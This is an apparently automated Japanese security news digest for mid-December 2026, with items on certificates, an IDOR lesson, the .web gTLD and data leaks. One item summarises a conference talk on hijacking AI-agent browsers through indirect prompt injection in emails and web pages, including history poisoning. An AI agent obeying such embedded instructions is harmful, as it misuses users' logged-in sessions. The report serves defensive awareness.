- **なぜ重要か**: NII は「協議の結果にかかわらず、12/19 に失効される可能性がある」と明記している。秘密鍵の漏えいではないので、鍵を作り直す必要はないが、証明書の入れ替えは必要である。大学の診断や支援をしている場合は、対象のサーバーの一覧を早く作りたい。
- 出典: [UPKI 電子証明書発行サービス (2026-12-12)](https://certs.nii.ac.jp/news/20261212)

> そのほかの公的機関 (JPCERT/CC・IPA・NISC・警察庁・金融庁・個人情報保護委員会) の 12/12〜12/14 の新しい注意喚起・ガイドラインは確認できなかった (週末のため)。

### 国内製品の脆弱性 (JVN)

> 直近2日間に該当する新規ニュースは確認できませんでした。

(JVN の RSS と JVN iPedia の新着は、どちらも 12/11 の公開分が最新だった。12/11 の日立 Hitachi Advanced Database・JP1、Splunk SOAR などは 12/12〜12/13 号に掲載済み。)

### 国内コミュニティ・研究・イベント

### [2026-12-14] CODE BLUE 2026 の講演「PleaseFix」のレポート: AI ブラウザーの乗っ取りと、履歴を汚染して後の処理に影響を残す手法
- **何が起きたか**: サイバーセキュリティクラウドのテックブログ (Zenn) が、CODE BLUE 2026 (11/17〜18) の Zenity の Stav Cohen 氏と Michael Bargury 氏の講演をまとめた。「PleaseFix」は、AI エージェントを組み込んだブラウザーが、読んだメールや Web ページの指示を本来の作業の一部と受け取り、利用者の意図しない操作をする攻撃の分類である。攻撃者は AI と直接やりとりしなくてよい。ユーザーの依頼と攻撃者の指示を結びつける「Intent Collision」や、ブラウザーの履歴を汚して後の処理に影響を残す手法が紹介された。
- **なぜ重要か**: エージェント型のブラウザーは、ログイン済みのセッションをそのまま使う。間接プロンプトインジェクションの結果が、回答の変化ではなく「ログイン済みのサイトでの操作」になる。社内で AI ブラウザーを試す前に、どのサイトでの操作を許すかを決めておきたい (評価)。
- 出典: [Zenn (サイバーセキュリティクラウド、2026-12-14)](https://zenn.dev/cscloud_blog/articles/ef9b9a3398189b)

### [2026-12-12] GMO Developers「年末年始のバイブコーディング、セキュリティも気をつけて」: 診断員が Flask の住所録アプリで IDOR を解説
- **何が起きたか**: GMO インターネットグループのアドベントカレンダー 12 日目の記事。診断の仕事をする著者が、年賀状の住所録アプリを Flask で作った例を示した。`@login_required` があり、SQL もプレースホルダーを使っているのに、`/contacts/<id>` の ID を変えると他人のデータを見たり書き換えたりできる。「認証と認可は別物」として、機械的なチェック、AI によるレビュー、テストコードを書くことを勧めている。
- **なぜ重要か**: AI に作らせたアプリで最も多く見つかるのは、SQL インジェクションより認可の抜けだ、という現場の実感を示している。社内の勉強会の教材として使いやすい。
- 出典: [GMO Developers (2026-12-12)](https://developers.gmo.jp/technology/89786/)

### [2026-12-12] blog.jxck.io「新しい gTLD の .web ドメインについて」: 構想から 25 年余りで追加
- **何が起きたか**: Jxck 氏は、2000 年に構想があった .web が gTLD に加わったことを解説した。.com・.net が取り尽くされ、.io・.ai・.co のような国別ドメインが語呂合わせで使われてきた背景と、取得するかの判断を書いている。
- **なぜ重要か**: 新しい汎用ドメインの開放の直後は、ブランド名に似たドメインの先取りや、タイポスクワッティングが起きやすい。自社や顧客のブランドの `.web` の登録状況を確かめ、フィッシングの監視の対象に加えたい (評価)。
- 出典: [blog.jxck.io (2026-12-12)](https://blog.jxck.io/entries/2026-12-12/dot-web-gtld.html)

### [2026-12-13] @IT「退会者情報も、テスト環境の顧客データも狙われる」: パーク 24 と楽天証券の事例から、開発者が捨てるべき「安全神話」
- **何が起きたか**: @IT は、パーク 24 (タイムズカーの退会者を含む約 660 万件、運転免許証などの画像も外部送信の痕跡) と、楽天証券 (テスト環境に置いた本番の顧客データ) の事例を引いた。そのうえで、「退会者のデータを残す」「本番データをテスト環境にコピーする」という慣行が、AI で攻撃のコストが下がった今は通用しないと論じた。
- **なぜ重要か**: どちらの事例も既報だが、データの保有期間とテスト環境のデータ管理を「開発の設計の問題」として扱っている。診断の報告書で、脆弱性に加えて「不要なデータを持っていること」自体をリスクとして指摘する根拠に使える。
- 出典: [@IT (2026-12-13)](https://atmarkit.itmedia.co.jp/ait/articles/2612/13/news004.html)

---

<details><summary>取得状況 (デバッグ用)</summary>

- 巡回ソース数: 約 95 (RSS / Atom 79 本、記事ページ約 45 件、OSV の 9 つのエコシステムの `modified_id.csv` と OSV API の 91 件、NVD CVE API (12/12 08:00〜12/13 20:30 UTC に 297 件)、CISA KEV JSON 2 系統、EPSS API、Mozilla Bugzilla REST、oss-security の個別の投稿 6 件)
- 採用件数: AI技術=10 / AIセキュリティ=7 / セキュリティ=14 / CVE=15 / 国内インシデント=6 / 国内政策=2 / JVN=0 / 国内コミュニティ=4
- 除外理由内訳: 古すぎ=約 12 (Dragos の TurnTag (BleepingComputer 12/10 21:38 UTC)、LayerX の Zenn の記事 (11/27 公開、はてなで 12/13 に話題)、SharePoint の CVE-2026-56164 と PLUME CASTLE (12/11)、ShinyHunters の FBI (12/11)、CISA の指名の承認・Trump の AI のメモ (12/11 UTC)、Sony Camera Verify (サービス開始 12/2)) / 重複=約 40 (GPT-6.3 Astra、Anthropic の Risk Report と RSI (ITmedia 12/13 の後追い)、Tracebit のゲームの囮 (TechCrunch 12/13 の後追い)、Cloudflare の 1.1.1.1 のベルギー、SynthID と C2PA、myQ、EVE Online、Ryanair、Chaos、チェコ、ShadowWraith、HashiCorp、Ledger、Vite の KEV、NemesIIS の続報 (Dark Reading・ISC・Wiz)、PortSwigger「Pwned as intended」、d9・Convex・CircleCI・msquic の GHSA、楽天証券、食べログ、JAL・ANA の Amadeus の障害、セコムの Bugzilla) / 日付不明=0
- 取得失敗ソース:
  - CISA KEV: cisa.gov と GitHub のミラーのどちらも dateReleased が 2026-12-11T20:18Z のままで、12/12 以降の追加は確認できなかった (週末で更新がないとみられる)。
  - CISA の advisories の RSS、MSRC のブログの RSS、Google DeepMind・VentureBeat・CNET Japan・ZDNET Japan・マイナビの RSS: XML の解析に失敗。CNET Japan は記事ページを直接取得した。
  - SANS ISC の記事ページ: アクセスの制限で読めず、RSS の全文で代わりに読んだ。
  - NTT ドコモビジネスの「セキュリティ・キャンプ講師登壇記」(12/13): 本文を取得できず、採用を見送った。
  - ANA のお知らせのページ: クエリ文字列なしでは 404 で、ありで本文を取得した。掲載日はページに書かれていないため、日付は日経クロステックの記事で確認した。
  - カンナムオンニ: NHK の記事は冒頭の要約しか取れず、テレビ朝日系の配信記事は 404 だった。9 月の数字は検索結果の要約 (rocket-boys、Korea JoongAng Daily など) で補ったため、背景としてのみ書いた。
  - JVN・JPCERT/CC・IPA・Security NEXT・ScanNetSecurity・piyolog: 12/12〜12/13 (週末) の新しい記事はなかった。
  - npm で 12/13 に「〜-darwin-arm64 / -darwin-x64」という名前のパッケージ 10 件ほどが GitHub のマルウェア判定を受けた (@appthreat/parsa-darwin-x64、@acidify/yogurt-darwin-arm64 など)。判定の理由が公開されておらず、正規のプロジェクトのネイティブバイナリの誤検知の可能性も否定できないため、本文には載せなかった。続報があれば扱う。

</details>
